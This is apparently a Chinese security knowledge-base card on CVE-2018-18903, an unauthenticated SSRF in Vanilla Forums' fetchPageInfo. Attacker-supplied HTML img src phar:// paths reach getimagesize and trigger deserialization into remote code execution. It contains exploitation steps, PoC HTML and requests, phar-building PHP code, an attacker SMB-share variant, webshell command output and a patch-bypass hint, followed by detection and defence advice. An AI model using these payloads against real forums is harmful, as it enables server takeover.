---
id: web-php-deserialization-vanilla-fetchpageinfo-ssrf-html-img-phar-getimagesize
title: Vanilla 论坛 fetchPageInfo 未授权 SSRF：服务端解析攻击者 HTML 的 img src，phar:// 路径直入 getimagesize 触发 phar 反序列化（CVE-2018-18903）
type: scenario
domain: web
path: web/php/deserialization
technique: vanilla-fetchpageinfo-ssrf-html-img-phar-getimagesize-trigger
tags:
- php
- phar
- deserialization
- getimagesize
- ssrf
- vanilla
- html-parsing
- rce
cve:
- CVE-2018-18903
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:29:39+08:00'
  notes: 已对照原文核对（fetchPageInfo/absoluteSource/domGetImages 源码、路由 URL 编码、Windows UNC、exp 输出）；未实测 PoC
url: /docs/web/php/deserialization/web-php-deserialization-vanilla-fetchpageinfo-ssrf-html-img-phar-getimagesize/
draft: false
kb_aliases:
- Vanilla 论坛 phar 反序列化
- Vanilla fetchPageInfo SSRF
- domGetImages getimagesize phar
- absoluteSource scheme 保留
- 远程 HTML img src phar://
- 链接预览 图片抓取 触发 phar
- CVE-2018-18903
---

## 一句话结论

Vanilla 论坛 ImportController 的 `fetchPageInfo()` 可未授权访问：它对攻击者提供的 http(s) URL 发起请求（ProxyRequest，即 SSRF）、用 pQuery 解析返回的 HTML，再把每个 `<img>` 的 src 经 `absoluteSource()` 处理后交给 `getimagesize()`；`absoluteSource()` 对"已带 scheme"的 src 原样放行、无协议白名单，因此攻击者页面写 `<img src="phar:///path/to/uploaded.jpg">` 即会让服务端执行 `getimagesize('phar://…')`，打开 phar 并反序列化其 metadata（PHP 8.0 之前），再经应用自身的 POP 链升级为 RCE。

## 原理

- **未授权入口**：`class ImportController extends DashboardController` 中的
  ```php
  function fetchPageInfo($url, $timeout = 3, $sendCookies = false, $includeMedia = false) {
      $urlParts = parse_url($url);
      if ($urlParts === false || !in_array(val('scheme', $urlParts), ['http', 'https'])) {
          throw new Exception('Invalid URL.', 400);
      }
      $request = new ProxyRequest();
      $pageHtml = $request->request([
          'URL' => $url,
          'Timeout' => $timeout,
          'Cookies' => $sendCookies,
          'Redirects' => true,
      ]);
      ...
      $dom = pQuery::parseStr($pageHtml);
      ...
      if (count($pageInfo['Images']) == 0) {
          $images = domGetImages($dom, $url);
          $pageInfo['Images'] = array_values($images);
      }
  ```
  入口只校验 URL 的 scheme 是 http/https（即"必须打到一个真正的 HTTP 服务"，不是限制访问目标），随后 `ProxyRequest` 直接请求该 URL——攻击者可控 URL，构成 SSRF（原文将此 SSRF 单独报给厂商，被当作重复关闭、未修复）；随后 HTML 被 `pQuery::parseStr` 解析为 DOM。
- **从远程 HTML 到本地文件函数参数**：`domGetImages($dom, $url, $maxImages = 4)` 遍历 `$dom->query('img')`，把每个 img 的 `src` 经 `absoluteSource($srcPath, $url)` 后存进 `Src`，`width`/`height` 属性存进 `Width`/`Height`。`absoluteSource()` 的关键逻辑：
  ```php
  function absoluteSource($srcPath, $url) {
      if (!is_null(parse_url($srcPath, PHP_URL_SCHEME))) {   // 6
          return $srcPath;                                    // 7
      }
      ...
  }
  ```
  只要 src 字符串自身带 scheme（`parse_url($srcPath, PHP_URL_SCHEME)` 非 null），就**原样返回**，不再拼接基础 URL、也没有 scheme 白名单——`phar://…`、`file://…` 等任意包装器都保留。
- **sink：getimagesize**：domGetImages 后续循环中，若 img 没有同时给出 `height` 和 `width` 属性，就调用 `list($width, $height) = getimagesize($image);`。`getimagesize()` 是支持流包装器的文件函数：当路径以 `phar://` 开头时，PHP 会打开 phar 容器并反序列化其 manifest metadata（PHP 8.0 之前自动 `unserialize`），触发 metadata 中对象的魔术方法（如 `__destruct`）→ PHP object injection。
- **为什么由远程页面驱动而不是本地参数**：攻击者不需要在目标请求参数里直接出现 `phar://`（不少场景会被过滤/无法送达），而是让自己 HTTP 服务器返回 `<html><body><img src="phar://…">a</img></body></html>`，由服务端的页面抓取/解析逻辑"间接"把 phar 路径送进 getimagesize。这与"本地参数可控直入 getimagesize"的常见 phar 触发形成互补：入口是 SSRF 的响应内容。
- **路由与 URL 编码**：触发请求形如
  `GET /index.php?p=/dashboard/utility/fetchPageInfo/http:%2f%2f<attacker>:9090%2f`
  —— 作为 URL 传入的 `http://attacker:9090/` 必须做 URL 编码（`http:%2f%2f…%2f`），原文强调"URL 编码对漏洞利用至关重要"。
- **循环中的小细节**：`if (strpos($image, 'doubleclick.') != false) continue;`（弱比较，子串出现在非 0 位置才跳过）——构造 phar 路径避免出现 `doubleclick.` 即可；img 标签不要写 width/height 属性，否则会跳过 `getimagesize()`。
- **phar 文件落地（触发前提）**：
  - 原文 exp 使用 Vanilla 自身的图片上传功能上传 phar（本地 `poc.phar` 生成后 `rename("poc.phar", "poc.jpg")`），并从上传功能回显响应中拿到泄漏的文件名（如 `6O51ZT69P0S4.jpg`，位于 `/var/www/html/uploads/`）；原文注明该上传是管理员级身份验证功能，但表示这并不影响触发点本身未授权的性质。
  - **Windows 目标无需上传**：`<img src="phar:////attacker/share/test.phar">` 即 UNC 路径 `\\attacker\share\test.phar`，PHP 直接经 SMB 从攻击者远程共享读取 phar（原文称已验证可行）。
  - **Unix 目标**：存在不检查文件内容的上传点（且能泄漏落盘路径）即可传 phar；或用 phpinfo/竞争条件泄漏已上传的临时文件、`/proc/self/fd` 等（原文引 Sam Thomas 的临时文件思路，称测试可行，细节见其公开 paper）。

## 触发条件

- 目标为存在该漏洞的 Vanilla Forums 版本（CVE-2018-18903；原文基于当时 GitHub 最新源码复现，未给出明确版本区间，官方未提供 CVE）。
- `fetchPageInfo` 在未授权状态下可达（`/index.php?p=/dashboard/utility/fetchPageInfo/<urlencoded-url>`）；入口 URL 必须是 http/https。
- 攻击者能运行一台 HTTP 服务器并控制其返回的 HTML。
- 目标 PHP 在访问 `phar://` 时自动反序列化 phar metadata（该时代 PHP 8.0 之前），且应用内存在可用 POP 链（如 [[web-php-deserialization-vanilla-gdn-configuration-source-pop-arbitrary-config-write]] 的 Gdn_Configuration 链）。
- 服务器上存在一个可读的 phar 文件：能把它放到服务器本地某绝对路径（上传点）并获知路径；Windows 上可用 `phar:////attacker/share/test.phar` 指向攻击者 SMB 共享，免上传。

## 利用步骤

1. 本地生成含 POP 链 metadata 的 phar（见关联 POP 链卡与 PoC），改名成图片后缀（如 `poc.jpg`）。
2. 把 phar 放到目标服务器可读位置：走目标自带图片上传并记录泄漏出的文件名（如 `/var/www/html/uploads/6O51ZT69P0S4.jpg`）；Windows 目标可直接开启攻击者 SMB 共享，用 `phar:////attacker/share/test.phar`。
3. 攻击者 HTTP 服务器返回 HTML：`<html><body><img src="phar:///var/www/html/uploads/6O51ZT69P0S4.jpg">a</img></body></html>`（不要给 img 写 width/height 属性）。
4. 请求 `http://target/index.php?p=/dashboard/utility/fetchPageInfo/http:%2f%2f<attacker>:9090%2f`（URL 必须编码）。
5. 服务端拉取 HTML → pQuery 解析 → domGetImages → `getimagesize('phar://…')` → phar metadata 反序列化 → `__destruct` 触发 POP 链（原文实现在此步完成任意 PHP 配置写入并落地 shell）。
6. 原文 exp 输出：`uploaded phar! / leaked phar name 6O51ZT69P0S4.jpg! / starting http server... / triggered callback for phar! / triggered a write! / shell at: http://172.16.175.143/?c=phpinfo();`，随后 `curl -sSG "http://target/?c=system('id');"` 回显 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`。

## PoC

```text
# 攻击者 HTTP 服务器返回的页面
<html><body><img src="phar:///var/www/html/uploads/<uploaded>.jpg">a</img></body></html>

# 触发（请求中 URL 参数需 URL 编码）
GET /index.php?p=/dashboard/utility/fetchPageInfo/http:%2f%2f<attacker>:9090%2f HTTP/1.1
Host: <target>
```

Windows（UNC 远程共享，免上传）：

```html
<html><body><img src="phar:////attacker/share/test.phar">a</img></body></html>
```

phar 生成（metadata 对象图见关联 POP 链卡）：

```php
$phar = new Phar('poc.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->setMetadata(new Gdn_Configuration());   // 实际为 Gdn_Configuration -> Gdn_ConfigurationSource 对象图
$phar->stopBuffering();
rename("poc.phar", "poc.jpg");
```

## 变体与关联

- 关联（POP 链，最终 RCE 的另一半）：[[web-php-deserialization-vanilla-gdn-configuration-source-pop-arbitrary-config-write]] — `Gdn_Configuration::__destruct → shutdown → Gdn_ConfigurationSource::save → format 变量名注入 → tempnam+rename 覆盖 conf/constants.php`。
- 同类 sink 对照（都是 getimagesize + phar，但入口不同）：[[web-php-deserialization-phar-getimagesize-sandbox-upload-include-once-rce]]（本地 GET 参数直入 getimagesize）、[[web-php-deserialization-magento-wysiwyg-directive-phar-getimagesize]]（后台 POST 参数解码）、[[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]]（前台参数 thumb）、[[web-php-deserialization-qibo-cms-image-headers-phar-avatar-thinkphp50-webshell]]（图片头接口 url 参数）。本卡差异：phar 路径来自**攻击者远程 HTML 的 img src**，经 SSRF 拉取 + 服务端 HTML 解析间接送入 getimagesize。
- 通用化：任何"URL 预览 / 链接抓取 / 图片抓取 / OG 元信息"类功能，若抓取远程 HTML 后对其中的 img src（或同类 URL 属性）调用 `getimagesize` 等文件函数且不做 scheme 白名单，都可套用本触发；同理也可把 src 设为 `file://`、内网 `http://` 等作为 SSRF/文件探测原语。
- 变体：Windows 下用 `phar:////attacker/share/x.phar` UNC 共享免上传；img 带 width/height 会跳过 getimagesize（不要加）；路径避免 `doubleclick.` 子串。
- 边界：phar 路径是服务器视角的绝对路径（__destruct 上下文无可靠 cwd，需先获知路径）；PHP 8.0+ 不再自动反序列化 phar metadata；无可用 POP 链时只有 object injection；入口 URL 支持重定向（`Redirects => true`），远程页面的 host 必须是攻击者可访问的 HTTP 服务。
- 官方修复方向（原文补丁）：给 `absoluteSource` 增加 scheme 校验与一组单测（root/relative/scheme/schema-less/bad scheme 等用例，bad scheme 返回空串），作者暗示测试用例可能不完整，可尝试构造绕过。

## 检测与防御

- 检测：访问日志中 `p` 参数含 `/dashboard/utility/fetchPageInfo/`；Web 进程对外发起非预期 HTTP 请求（尤其带编码 URL）；上传目录图片中出现 `__HALT_COMPILER();` phar 结构；phar 元数据反序列化引发的异常或 `__destruct` 阶段写文件行为（conf 目录临时 `config*` 文件出现后消失——tempnam+rename）。
- 防御：对 `absoluteSource`/domGetImages 的 src 做协议白名单（只允许 http/https 或站内相对路径），拒绝 `phar://` 等包装器；`fetchPageInfo` 加鉴权并限制可访问网段（防 SSRF）；不在服务端对不可信路径调用 `getimagesize()`；升级 PHP 8+ 或 `stream_wrapper_unregister('phar')`；上传文件内容检测 + 重命名，禁止 Web 目录内出现 phar 结构；conf 目录对 Web 进程只读。
